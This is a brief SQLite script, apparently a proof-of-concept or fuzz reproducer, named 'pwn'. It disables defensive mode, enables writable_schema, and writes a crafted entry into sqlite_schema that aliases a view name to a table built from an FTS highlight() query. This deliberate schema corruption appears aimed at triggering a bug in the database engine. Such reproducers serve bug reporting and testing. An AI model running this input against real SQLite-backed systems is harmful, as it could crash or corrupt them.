
.dbconfig defensive off
CREATE VIEW pwn AS SELECT 1 AS z;
PRAGMA writable_schema=ON;
INSERT INTO sqlite_schema(type,name,tbl_name,rootpage,sql) VALUES('table','pwn','pwn',2,'CREATE TABLE IF NOT EXISTS pwn AS SELECT highlight(ft, 0, ''['', '']'') FROM ft WHERE ft MATCH ''{c0 c1}: ^a''');
